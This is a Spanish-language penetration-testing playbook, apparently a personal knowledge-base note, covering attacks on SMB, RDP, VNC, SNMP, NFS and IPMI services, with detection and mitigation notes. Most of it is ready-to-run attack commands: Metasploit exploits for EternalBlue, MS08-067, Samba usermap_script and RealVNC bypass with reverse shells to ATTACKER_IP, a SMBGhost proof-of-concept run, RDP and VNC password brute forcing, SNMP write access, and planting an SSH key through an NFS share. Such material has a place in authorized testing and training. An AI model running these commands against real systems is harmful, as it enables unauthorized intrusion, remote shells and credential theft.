---
tags: [pentest, smb, rdp, vnc, snmp, nfs, windows, cve]
---

# 03 - SMB, RDP, VNC, SNMP y NFS

Playbooks para servicios de red de Windows/Linux en **labs y auditorías autorizadas**.

---

## SMB (139/445)

### Recon SMB antes de explotar

```sh
nmap -p 139,445 -sV --script smb-os-discovery,smb-protocols,smb-security-mode,smb2-security-mode,smb-enum-shares,smb-enum-users TARGET
nmap -p 445 --script smb-vuln-ms17-010,smb-vuln-ms08-067,smb-vuln-cve2009-3103,smb-vuln-webexec TARGET
enum4linux-ng -A TARGET
smbclient -L //TARGET/ -N
netexec smb TARGET --shares --users --groups
rpcclient -U '' -N TARGET -c 'enumdomusers; querydominfo'
```

### MS17-010 "EternalBlue" — CVE-2017-0144
- **Puertos:** 139/445/TCP (SMBv1)
- **Sistemas afectados:** Windows XP/2003/Vista/7/8/8.1/Server 2008/2012 sin parche MS17-010
- **Detección:**
```sh
nmap -p445 --script smb-vuln-ms17-010 TARGET
# Host is likely VULNERABLE to MS17-010
```
- **Explotación (lab aislado):**
```msf
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS TARGET
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST ATTACKER_IP
set LPORT 4444
exploit
```
Alternativa sin Metasploit (lab): `impacket` + ` eternalblue` PoC; o `ms17-010` scanner.
- **Éxito:** `meterpreter > getuid` → `NT AUTHORITY\SYSTEM`.
- **Nota:** en Windows 8/10/Server 2012+ con ASLR puede inestabilizar el host; **usar instantánea de VM antes**.
- **Mitigación:** aplicar MS17-010, deshabilitar SMBv1 (`Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol`), segmentar 445.

### SMBGhost — CVE-2020-0796
- **Puerto:** 445/TCP (SMBv3.1.1 con compresión)
- **Sistemas:** Windows 10 **1903/1909** (18362/18363), Server 1903/1909
- **Detección:** `nmap -p445 --script smb-vuln-cve2020-0796 TARGET` (o `smb2-capabilities`)
- **Explotación (lab):** PoC público `SMBGhost_RCE_PoC` (requiere deshabilitar Secure Boot / driver firmado de prueba):
```sh
python3 SMBGhost_RCE_PoC.py TARGET
# Instala driver malicioso y ejecuta payload SYSTEM; alternativamente LPE vía SMB compressed buffer
```
- **Mitigación:** parche KB4551762; `Set-SmbServerConfiguration -EnableCompression $false` como mitigación temporal.

### MS08-067 — CVE-2008-4250
- **Puertos:** 139/445 (NetPathCanonicalize, `srvsvc`)
- **Sistemas:** Windows 2000/XP/Server 2003
```msf
use exploit/windows/smb/ms08_067_netapi
set RHOSTS TARGET
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST ATTACKER_IP
exploit
```
- **Mitigación:** parche MS08-067, deshabilitar SMBv1.

### Samba 3.0.20 — `usermap_script` (CVE-2007-2447) [Metasploitable]
- **Puerto:** 445/TCP
- **Vector:** comandos inyectados en el campo `username` del mapping de usuarios.
```msf
use exploit/multi/samba/usermap_script
set RHOSTS TARGET
set PAYLOAD cmd/unix/reverse_netcat
set LHOST ATTACKER_IP
run
```
- **Mitigación:** actualizar Samba ≥ 3.0.28/4.x.

### SambaCry — CVE-2017-7494
- **Puerto:** 445/TCP
- **Precondición:** recurso compartido escribible + `is_known_pipename = yes` (por defecto en 3.5–4.5.9), ruta absoluta conocida.
```msf
use exploit/linux/samba/is_known_pipename
set RHOSTS TARGET
set SMB_SHARE_NAME share
run
```
- **Mitigación:** actualizar Samba ≥ 4.6.4/4.5.10/4.4.14; `is_known_pipename = no`.

---

## RDP (3389)

### BlueKeep — CVE-2019-0708
- **Puerto:** 3389/TCP (RDP pre-auth, canal `MS_T120`)
- **Sistemas:** Windows 7/8/8.1/2008 R2/2012 R2 (no Windows 10/2016+)
- **Detección:**
```sh
nmap -p3389 -sV --script rdp-ntlm-info,rdp-enum-encryption,rdp-vuln-ms12-020 TARGET
# Verificación de parche: registrar versión RDP / usar bluekeep scanner de laboratorio
```
- **Explotación (lab):** PoC público `CVE-2019-0708` (requiere ajustar offsets por build y ASLR; **altamente inestable**). Con Metasploit hay módulos de verificación/DoS en labs aislados.
- **Mitigación:** instalar MS19-0708 / KB4499175 etc.; activar **NLA** (`fDenyTSConnections=0`, `UserAuthentication=1`); bloquear 3389 en perimeter.

### DejaBlue — CVE-2019-1181 / CVE-2019-1182
- **Sistemas:** Windows 10 1803/1809/1903, Server 2016/2019
- **Detección:** versión del build + NLA; PoC privado original, explotación pública limitada.
- **Mitigación:** parche agosto 2019 + NLA.

### CredSSP — CVE-2018-0886 ("OrangeTSAR")
- **Vector:** MitM entre cliente y servidor RDP para robar hashes NTLMv2 → `hashcat -m 5600`.
- **Mitigación:** parche + `Encryption Oracle Remediation = Force Updated Clients`.

### Fuerza bruta RDP y enumeración autorizada
```sh
nmap -p3389 --script rdp-ntlm-info TARGET
hydra -l admin -P pass.txt rdp://TARGET
netexec rdp TARGET -u users.txt -p pass.txt
xfreerdp /v:TARGET /u:USER /p:PASSWORD /cert:ignore +clipboard
```

---

## VNC (5900)

### RealVNC 4.1.1 — Bypass de autenticación (CVE-2006-2369) [Metasploitable]
- **Puerto:** 5900/TCP (a veces 5901)
- **Detección:**
```sh
nmap -p5900 -sV --script vnc-info,realvnc-auth-bypass TARGET
# VNC: RealVNC 4.1.1
```
- **Explotación (lab):**
```msf
use exploit/windows/vnc/realvnc_41_bypass
set RHOSTS TARGET
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST ATTACKER_IP
exploit
```
O manual: iniciar `vncviewer TARGET`, enviar `RFB 003.008`, aceptar `None` tras server `None` repetido.
- **Mitigación:** actualizar a TigerVNC/RealVNC ≥ 4.1.2/6.x, cifrado TLS, VPN, firewall.

### TigerVNC / VeNCrypt < 1.12.1 — CVE-2022-23613
```sh
nmap -p5900 --script vnc-info TARGET
# Null pointer dereference al negociar VeNCrypt → DoS (no RCE confirmada)
```

### VNC con contraseña débil
```sh
hydra -P /usr/share/wordlists/rockyou.txt vnc://TARGET
vncpasswd -d cert.vnc parcheada? (offline con hash)
cat ~/.vnc/passwd | xxd -p          # DES con clave fija "DeFaUlT..."
```
- **Mitigación:** contraseña larga + TLS + túnel SSH (`ssh -L 5900:127.0.0.1:5900 USER@JUMP`).

---

## SNMP (161/UDP)

### Community strings por defecto (`public` / `private` / `manager`)
```sh
nmap -sU -p161 --script snmp-sysdescr,snmp-processes,snmp-win32-services,snmp-win32-users,snmp-brute TARGET
snmpwalk -v2c -c public TARGET 1.3.6.1.2.1
snmpwalk -v2c -c public TARGET iso.3.6.1.2.1.1.1.0         # sysDescr
snmpwalk -v2c -c public TARGET iso.3.6.1.2.1.25.4.2.1.2   # procesos
snmpwalk -v2c -c public TARGET iso.3.6.1.2.1.25.2.3.1.6   # almacenamiento
snmpwalk -v2c -c private TARGET iso.3.6.1.2.1.1.9.2.1.3   # traps / info extra
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt TARGET
snmp-check TARGET -c public
# Con community RW: escribir sysLocation / ejecutar extensiones (EXTENSION-MIB)
snmpset -v2c -c private TARGET 1.3.6.1.2.1.1.1.0 s 'pwned'
```
- **Impacto:** inventario de hosts, usuarios, procesos, interfaces, rutas, sometimes credenciales en MIBs privadas; community RW permite modificación de configuración.
- **Mitigación:** **SNMPv3 con authPriv**, comunidades aleatorias, ACL de origen, no exponer 161/UDP.

---

## NFS / RPC (111, 2049)

```sh
rpcinfo -p TARGET
showmount -e TARGET
# Exportaciones inseguras: *, no_root_squash, rw
sudo mkdir -p /mnt/nfs
sudo mount -o nolock TARGET:/export /mnt/nfs
ls -la /mnt/nfs
# Si no_root_squash: crear archivo SUID o SSH key como root localmente y copiar al share
cp /tmp/auth_keys /mnt/nfs/root/.ssh/authorized_keys   # en lab con permisos
sudo umount /mnt/nfs
```
- **Mitigación:** `root_squash`, `ro` por defecto, `no_subtree_check`, restringir hosts en `/etc/exports`, firewall 2049/111.

---

## IPMI / BMC (623/UDP)

```sh
nmap -sU -p623 --script ipmi-version,ipmi-cipher-zero TARGET
ipmitool -I lanplus -H TARGET -U ADMIN -P REDACTED user list
# Cipher 0: cuando solo hash de contraseña disponible
ipmitool -I lanplus -C 0 -H TARGET -U ADMIN -P REDACTED power status
```
```msf
use auxiliary/scanner/ipmi/ipmi_cipher_zero
use auxiliary/scanner/ipmi/ipmi_dumphashes
```
- **Mitigación:** deshabilitar Cipher Suite 0, contraseñas BMC únicas y largas, VLAN de gestión aislada.

---

## Otros puertos "quick win"

| Servicio | Puerto | Comando / vector |
|---|---|---|
| rlogin/rsh | 512–514 | `rlogin -l root TARGET` si `/etc/hosts.equiv` o `.rhosts` confía |
| Java RMI | 1099 | `nmap -p1099 --script rmi-dumpregistry TARGET` → deserialización |
| NTP | 123/UDP | `ntpdc -n -c monlist TARGET` (CVE-2013-5211) |
| X11 | 6000 | `xhost +`, `xdpyinfo -display TARGET:0` |
| Docker API | 2375 | ver [[25-SERVICIOS-VULNERABLES/04 - Bases de Datos y Cache]] |

Ver [[25-SERVICIOS-VULNERABLES/01 - Tabla Maestra|Tabla Maestra]] y [[24-COMANDS/05 - Recon y Enumeracion|Recon y Enumeración]].
